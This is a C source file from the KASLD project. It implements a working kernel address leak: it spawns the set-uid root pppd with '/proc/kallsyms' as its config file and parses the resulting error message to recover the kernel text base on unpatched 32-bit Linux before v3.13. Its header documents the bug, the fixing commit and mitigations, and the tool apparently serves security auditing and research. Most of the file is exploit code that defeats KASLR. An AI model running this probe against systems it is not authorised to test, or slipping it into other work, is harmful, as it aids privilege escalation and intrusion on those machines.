// This file is part of KASLD - https://github.com/bcoles/kasld
//
// /proc/kallsyms printed its addresses with %pK, and kptr_restrict=1 lets a
// CAP_SYSLOG reader have them. The file's permissions are checked at open() and
// the capability at read(), so a set-uid program that opens the file for its
// user and then reads it as root was given the addresses. From v3.13 the
// reader's effective ids must also equal its real ones, which a set-uid program
// run by another user does not meet; from v4.15 the decision is made at open().
// pppd is set-uid root and returns a portion of the first line of
// user-specified files. On 32-bit systems, the first line
// of /proc/kallsyms contains the startup symbol.
//
// Leak primitive:
//   Data leaked:      kernel text base address (first /proc/kallsyms symbol)
//   Kernel subsystem: net/ppp + fs/proc — pppd reads /proc/kallsyms via set-uid
//   Data structure:   /proc/kallsyms first line (kernel startup symbol address)
//   Address type:     virtual (kernel text)
//   Method:           parsed
//   Patched:          v3.13 (commit 312b4e226951; %pK compares the reader's
//                     effective and real ids)
//   Status:           fixed in v3.13, and in stable kernels that took the fix
//   Access check:     kptr_restrict, against the capability of whoever calls
//                     read()
//   Source:
//   https://elixir.bootlin.com/linux/v3.12/source/lib/vsprintf.c
//
// Mitigations:
//   Patched in v3.13. kptr_restrict=2 hides the addresses from every reader.
//   Requires set-uid pppd binary to be installed.
//
// Subprocess invocation:
//   posix_spawnp (not popen). The leak relies on pppd's syscall sequence
//   inside the kernel (open() then read() of /proc/kallsyms while suid),
//   NOT on shell expansion of the command line — so the shell is pure
//   weight here. posix_spawnp gives an explicit argv array, no shell, no
//   metacharacter interpretation, and the same effective semantics. The
//   "2>&1" effect is replicated by dup2'ing the pipe write-end to BOTH
//   stdout and stderr in posix_spawn_file_actions.
//
// References:
// https://www.openwall.com/lists/kernel-hardening/2013/10/14/2
// https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=312b4e226951f707e120b95b118cbc14f3d162b2
//
// 32-bit-kernel only — gated at compile time. The pre-v3.13 kernel bug
// affects every architecture, but the exploit technique relies on the
// FIRST line of /proc/kallsyms being _stext, which is the case on 32-bit
// kernels. On 64-bit kernels the first symbol is typically a per-CPU
// variable at address 0 and the technique returns a garbage address.
// ---
// <bcoles@gmail.com>

#if __SIZEOF_LONG__ != 4
#error "Architecture is not supported"
#endif

#define _GNU_SOURCE
#include "include/kasld/api.h"
#include "include/kasld/cli.h"
#include <errno.h>
#include <spawn.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>
/* `environ` is declared by <unistd.h> under _GNU_SOURCE on glibc + musl. */

KASLD_EXPLAIN(
    "Before v3.13, a set-UID program that opened /proc/kallsyms for its user "
    "and read it as root was given the addresses that kptr_restrict=1 hides "
    "from that user. The set-UID-root pppd binary accepts a 'file' "
    "argument and parses it as a configuration file. When given "
    "/proc/kallsyms, pppd opens and reads the file as root, then prints "
    "an error containing the first address token: 'unrecognized option "
    "<addr>'. On 32-bit systems the first kallsyms entry is typically "
    "_stext. Fixed in v3.13 by comparing the reader's effective and real "
    "ids.");

KASLD_META("method:parsed\n"
           "phase:inference\n"
           "discloses:virtual\n"
           "source:live\n"
           "sysctl:kptr_restrict>=1\n"
           "patch:v3.13\n");

/* Spawn `pppd file /proc/kallsyms` with stdout + stderr captured. Returns
 * a FILE* read handle on success (caller must fclose + waitpid via the
 * out-parameters), NULL on spawn failure. */
static FILE *spawn_pppd(pid_t *child_out) {
  int pipefd[2];
  if (pipe(pipefd) < 0) {
    kasld_errno("pipe");
    return NULL;
  }

  posix_spawn_file_actions_t actions;
  if (posix_spawn_file_actions_init(&actions) != 0) {
    close(pipefd[0]);
    close(pipefd[1]);
    return NULL;
  }
  /* Close the read end in the child, then dup the write end to both
   * stdout and stderr (the "2>&1" effect — pppd's error message goes to
   * stderr, but capturing both is harmless and matches the prior
   * behaviour). Close the original write fd after the dups. */
  posix_spawn_file_actions_addclose(&actions, pipefd[0]);
  posix_spawn_file_actions_adddup2(&actions, pipefd[1], STDOUT_FILENO);
  posix_spawn_file_actions_adddup2(&actions, pipefd[1], STDERR_FILENO);
  posix_spawn_file_actions_addclose(&actions, pipefd[1]);

  /* posix_spawnp's argv is `char *const argv[]` — string literals would
   * trip -Wcast-qual. Use mutable char[] arrays so the argv pointers are
   * legitimately non-const. */
  char arg0[] = "pppd";
  char arg1[] = "file";
  char arg2[] = "/proc/kallsyms";
  char *const argv[] = {arg0, arg1, arg2, NULL};
  pid_t pid;
  int rc = posix_spawnp(&pid, "pppd", &actions, NULL, argv, environ);
  posix_spawn_file_actions_destroy(&actions);
  close(pipefd[1]); /* parent doesn't write */
  if (rc != 0) {
    errno = rc;
    kasld_errno("posix_spawnp pppd");
    close(pipefd[0]);
    return NULL;
  }

  FILE *f = fdopen(pipefd[0], "r");
  if (!f) {
    kasld_errno("fdopen");
    close(pipefd[0]);
    /* Best-effort reap; child likely terminates shortly after pipe close. */
    waitpid(pid, NULL, 0);
    return NULL;
  }
  *child_out = pid;
  return f;
}

static unsigned long get_kernel_addr_pppd_kallsyms(void) {
  char *addr_buf;
  unsigned long addr = 0;
  char buf[1024];

  kasld_info("trying 'pppd file /proc/kallsyms' (via posix_spawn) ...");

  pid_t pid = -1;
  FILE *f = spawn_pppd(&pid);
  if (!f)
    return 0;

  if (fgets(buf, sizeof(buf) - 1, f) == NULL) {
    kasld_errno("fgets");
    fclose(f);
    waitpid(pid, NULL, 0);
    return 0;
  }

  fclose(f);
  waitpid(pid, NULL, 0);

  /* pppd: In file /proc/kallsyms: unrecognized option 'c1000000' */
  if (strstr(buf, "unrecognized option") == NULL)
    return 0;

  addr_buf = strstr(buf, "'");
  if (addr_buf == NULL)
    return 0;

  if (!kasld_addr_parse(&addr_buf[1], 16, &addr, NULL))
    return 0;

  if (kasld_addr_is_kernel_text(addr))
    return addr;

  return 0;
}

int main(void) {
  if (kasld_skip_live_probe("pppd"))
    return 0;
  /* Live probe: spawns set-uid pppd and reads its leaked kernel pointer from
   * the running kernel. */
  unsigned long addr = get_kernel_addr_pppd_kallsyms();
  if (!addr) {
    kasld_err("no kernel address found via pppd");
    return 0;
  }

  kasld_found("leaked kernel symbol: %lx", addr);
  kasld_info("possible kernel base: %lx", kasld_floor_text_base(addr));
  kasld_result_sample(KASLD_TYPE_VIRT, REGION_KERNEL_TEXT, addr, NULL,
                      CONF_PARSED);

  return 0;
}
